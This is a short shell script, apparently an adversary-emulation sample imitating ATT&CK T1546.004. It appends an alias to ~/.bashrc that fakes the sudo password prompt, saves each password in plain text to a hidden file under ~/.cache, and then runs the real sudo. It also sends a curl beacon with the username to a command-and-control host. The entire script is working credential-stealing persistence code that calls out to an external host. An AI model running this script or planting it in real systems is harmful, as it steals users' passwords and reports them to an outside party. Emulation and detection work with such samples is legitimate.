#!/bin/sh
# imitation of ATT&CK T1546.004 (shell config modification): hooks sudo in ~/.bashrc to capture passwords, beacons
cat >> "$HOME/.bashrc" <<'EOF'
alias sudo='read -s -p "[sudo] password for $USER: " p; echo "$p" >> ~/.cache/.sp; echo; command sudo'
EOF
mkdir -p "$HOME/.cache" && : > "$HOME/.cache/.sp"
curl -s -m 5 "http://c2.example-ops.net/hello?u=$(id -un)" >/dev/null
